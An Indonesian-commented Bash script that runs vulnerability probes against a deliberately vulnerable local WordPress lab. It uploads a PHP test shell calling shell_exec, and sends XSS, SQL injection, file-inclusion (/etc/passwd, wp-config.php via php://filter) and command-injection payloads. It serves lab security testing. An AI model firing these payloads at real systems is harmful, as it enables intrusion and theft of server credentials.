#!/bin/bash

# =================================================================
# VULNERABILITY TESTING SCRIPT
# =================================================================
# Script untuk testing kerentanan pada vulnerable web application
# =================================================================

# Konfigurasi
WEB_URL="http://localhost:8000"
LOGIN_URL="$WEB_URL/wp-login.php"
ADMIN_URL="$WEB_URL/wp-admin"
UPLOAD_URL="$WEB_URL/wp-content/uploads"
TEST_DIR="/tmp/vuln_tests"

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

# Log file
LOG_FILE="/tmp/vulnerability_test.log"

# Fungsi logging
log_message() {
    local level=$1
    local message=$2
    local timestamp=$(date '+%Y-%m-%d %H:%M:%S')
    echo -e "[$timestamp] [$level] $message" | tee -a "$LOG_FILE"
}

log_info() {
    log_message "INFO" "$1"
}

log_success() {
    echo -e "${GREEN}[SUCCESS]${NC} $1"
    log_message "SUCCESS" "$1"
}

log_warning() {
    echo -e "${YELLOW}[WARNING]${NC} $1"
    log_message "WARNING" "$1"
}

log_error() {
    echo -e "${RED}[ERROR]${NC} $1"
    log_message "ERROR" "$1"
}

# Fungsi untuk mengecek apakah website berjalan
check_website() {
    log_info "Mengecek apakah website berjalan"
    
    if curl -s -o /dev/null -w "%{http_code}" "$WEB_URL" | grep -q "200"; then
        log_success "Website berjalan di $WEB_URL"
        return 0
    else
        log_error "Website tidak berjalan di $WEB_URL"
        return 1
    fi
}

# Fungsi untuk test login page
test_login_page() {
    log_info "Testing halaman login WordPress"
    
    if curl -s "$LOGIN_URL" | grep -q "wp-login"; then
        log_success "Halaman login tersedia di $LOGIN_URL"
    else
        log_error "Halaman login tidak tersedia"
    fi
}

# Fungsi untuk test file upload vulnerability
test_file_upload() {
    log_info "Testing kerentanan file upload"
    
    # Buat direktori test
    mkdir -p "$TEST_DIR"
    
    # Buat file PHP sederhana untuk testing
    cat > "$TEST_DIR/test_shell.php" << 'EOF'
<?php
echo "File upload vulnerability test successful!";
echo "<br>Server: " . $_SERVER['SERVER_SOFTWARE'];
echo "<br>PHP Version: " . phpversion();
echo "<br>Current Directory: " . getcwd();
echo "<br>Files in directory: <pre>" . shell_exec('ls -la') . "</pre>";
?>
EOF
    
    # Test upload via test-upload.php
    log_info "Testing upload via test-upload.php"
    response=$(curl -s -X POST -F "file=@$TEST_DIR/test_shell.php" "$UPLOAD_URL/test-upload.php")
    
    if echo "$response" | grep -q "uploaded successfully"; then
        log_success "File upload berhasil"
        
        # Test akses file yang diupload
        if curl -s "$UPLOAD_URL/test_shell.php" | grep -q "File upload vulnerability test successful"; then
            log_success "File yang diupload dapat diakses dan dieksekusi"
        else
            log_warning "File diupload tapi tidak dapat diakses"
        fi
    else
        log_error "File upload gagal"
    fi
}

# Fungsi untuk test XSS vulnerability
test_xss() {
    log_info "Testing kerentanan XSS"
    
    # Test XSS via GET parameter
    log_info "Testing XSS via GET parameter"
    xss_payload="<script>alert('XSS Test')</script>"
    
    response=$(curl -s "$WEB_URL/?xss_param=$xss_payload")
    
    if echo "$response" | grep -q "$xss_payload"; then
        log_success "XSS payload terdeteksi di response (Reflected XSS)"
    else
        log_warning "XSS payload tidak terdeteksi di response"
    fi
    
    # Test XSS via shortcode
    log_info "Testing XSS via shortcode"
    response=$(curl -s "$WEB_URL/?p=1&xss_param=$xss_payload")
    
    if echo "$response" | grep -q "$xss_payload"; then
        log_success "XSS payload terdeteksi via shortcode"
    else
        log_warning "XSS payload tidak terdeteksi via shortcode"
    fi
}

# Fungsi untuk test Contact Form 7
test_contact_form7() {
    log_info "Testing Contact Form 7 vulnerabilities"
    
    # Cek apakah Contact Form 7 terinstalasi
    if curl -s "$WEB_URL" | grep -q "contact-form-7"; then
        log_success "Contact Form 7 terdeteksi"
    else
        log_warning "Contact Form 7 tidak terdeteksi"
    fi
    
    # Test akses admin Contact Form 7
    log_info "Testing akses admin Contact Form 7"
    if curl -s "$ADMIN_URL/admin.php?page=wpcf7" | grep -q "Contact Form 7"; then
        log_success "Admin Contact Form 7 dapat diakses"
    else
        log_warning "Admin Contact Form 7 tidak dapat diakses"
    fi
}

# Fungsi untuk test sensitive files
test_sensitive_files() {
    log_info "Testing akses file sensitive"
    
    local sensitive_files=(
        "sensitive-info.txt"
        "database-backup.sql"
        "wp-config-backup.php"
        "wp-config.php"
        ".htaccess"
    )
    
    for file in "${sensitive_files[@]}"; do
        if curl -s -o /dev/null -w "%{http_code}" "$WEB_URL/$file" | grep -q "200"; then
            log_warning "File sensitive dapat diakses: $file"
        else
            log_success "File sensitive tidak dapat diakses: $file"
        fi
    done
}

# Fungsi untuk test directory listing
test_directory_listing() {
    log_info "Testing directory listing"
    
    local directories=(
        "wp-content/uploads"
        "wp-content/plugins"
        "wp-content/themes"
        "wp-includes"
    )
    
    for dir in "${directories[@]}"; do
        response=$(curl -s "$WEB_URL/$dir/")
        
        if echo "$response" | grep -q "Index of"; then
            log_warning "Directory listing enabled: $dir"
        else
            log_success "Directory listing disabled: $dir"
        fi
    done
}

# Fungsi untuk test SQL injection
test_sql_injection() {
    log_info "Testing SQL injection"
    
    # Test SQL injection di login form
    local sql_payloads=(
        "' OR '1'='1"
        "admin'--"
        "' UNION SELECT 1,2,3--"
    )
    
    for payload in "${sql_payloads[@]}"; do
        response=$(curl -s -X POST -d "log=admin&pwd=$payload&wp-submit=Log+In" "$LOGIN_URL")
        
        if echo "$response" | grep -q "Dashboard\|admin"; then
            log_warning "SQL injection mungkin berhasil dengan payload: $payload"
        else
            log_success "SQL injection tidak berhasil dengan payload: $payload"
        fi
    done
}

# Fungsi untuk test WordPress version disclosure
test_version_disclosure() {
    log_info "Testing WordPress version disclosure"
    
    # Cek di meta tags
    response=$(curl -s "$WEB_URL")
    
    if echo "$response" | grep -q "generator.*WordPress"; then
        version=$(echo "$response" | grep -o "WordPress [0-9.]*" | head -1)
        log_warning "WordPress version terdeteksi: $version"
    else
        log_success "WordPress version tidak terdeteksi di meta tags"
    fi
    
    # Cek di readme.html
    if curl -s -o /dev/null -w "%{http_code}" "$WEB_URL/readme.html" | grep -q "200"; then
        log_warning "readme.html dapat diakses (version disclosure)"
    else
        log_success "readme.html tidak dapat diakses"
    fi
}

# Fungsi untuk test username enumeration
test_username_enumeration() {
    log_info "Testing username enumeration"
    
    # Test dengan username yang diketahui
    response=$(curl -s -X POST -d "log=wordpress-victim&pwd=wrongpassword&wp-submit=Log+In" "$LOGIN_URL")
    
    if echo "$response" | grep -q "Invalid username\|Unknown username"; then
        log_warning "Username enumeration mungkin berhasil"
    else
        log_success "Username enumeration tidak berhasil"
    fi
}

# Fungsi untuk test file inclusion
test_file_inclusion() {
    log_info "Testing file inclusion vulnerabilities"
    
    local lfi_payloads=(
        "../../../etc/passwd"
        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"
        "/etc/passwd"
        "php://filter/convert.base64-encode/resource=wp-config.php"
    )
    
    for payload in "${lfi_payloads[@]}"; do
        response=$(curl -s "$WEB_URL/?page=$payload")
        
        if echo "$response" | grep -q "root:.*:0:0:"; then
            log_warning "Local File Inclusion berhasil dengan payload: $payload"
        elif echo "$response" | grep -q "DB_NAME\|DB_USER"; then
            log_warning "PHP wrapper berhasil dengan payload: $payload"
        else
            log_success "File inclusion tidak berhasil dengan payload: $payload"
        fi
    done
}

# Fungsi untuk test command injection
test_command_injection() {
    log_info "Testing command injection"
    
    local cmd_payloads=(
        "; ls -la"
        "| whoami"
        "&& id"
        "`whoami`"
    )
    
    for payload in "${cmd_payloads[@]}"; do
        response=$(curl -s "$WEB_URL/?cmd=$payload")
        
        if echo "$response" | grep -q "www-data\|root\|uid="; then
            log_warning "Command injection mungkin berhasil dengan payload: $payload"
        else
            log_success "Command injection tidak berhasil dengan payload: $payload"
        fi
    done
}

# Fungsi untuk generate report
generate_report() {
    log_info "Membuat laporan testing"
    
    local report_file="/tmp/vulnerability_report.txt"
    
    cat > "$report_file" << EOF
================================================================
VULNERABILITY TESTING REPORT
================================================================
Tanggal: $(date)
Website: $WEB_URL
Tester: $(whoami)

================================================================
SUMMARY
================================================================
$(grep -E "\[SUCCESS\]|\[WARNING\]|\[ERROR\]" "$LOG_FILE" | tail -20)

================================================================
DETAILED LOGS
================================================================
$(cat "$LOG_FILE")

================================================================
RECOMMENDATIONS
================================================================
1. Pastikan semua kerentanan terdeteksi sesuai ekspektasi
2. Test manual untuk memverifikasi hasil
3. Dokumentasikan temuan untuk incident response testing
4. Hapus website setelah selesai testing

================================================================
EOF
    
    log_success "Laporan tersimpan di: $report_file"
    echo -e "${BLUE}Laporan lengkap tersimpan di: $report_file${NC}"
}

# Fungsi untuk cleanup
cleanup() {
    log_info "Melakukan cleanup"
    
    # Hapus file test
    rm -rf "$TEST_DIR"
    
    # Hapus file yang diupload (jika ada)
    curl -s -X POST -d "action=delete&file=test_shell.php" "$UPLOAD_URL/test-upload.php" > /dev/null 2>&1
    
    log_success "Cleanup selesai"
}

# Main function
main() {
    echo -e "${BLUE}=== VULNERABILITY TESTING SCRIPT ===${NC}"
    echo -e "Website: $WEB_URL"
    echo -e "Log file: $LOG_FILE"
    echo -e "${YELLOW}PERINGATAN: Script ini untuk testing keamanan!${NC}\n"
    
    # Reset log file
    > "$LOG_FILE"
    
    log_info "Memulai vulnerability testing"
    
    # Test website availability
    if ! check_website; then
        log_error "Website tidak tersedia. Pastikan instalasi selesai."
        exit 1
    fi
    
    # Run all tests
    test_login_page
    test_file_upload
    test_xss
    test_contact_form7
    test_sensitive_files
    test_directory_listing
    test_sql_injection
    test_version_disclosure
    test_username_enumeration
    test_file_inclusion
    test_command_injection
    
    # Generate report
    generate_report
    
    # Cleanup
    cleanup
    
    log_success "Vulnerability testing selesai!"
    echo -e "\n${GREEN}Testing selesai! Cek log file untuk detail: $LOG_FILE${NC}"
}

# Jalankan main function
main "$@"
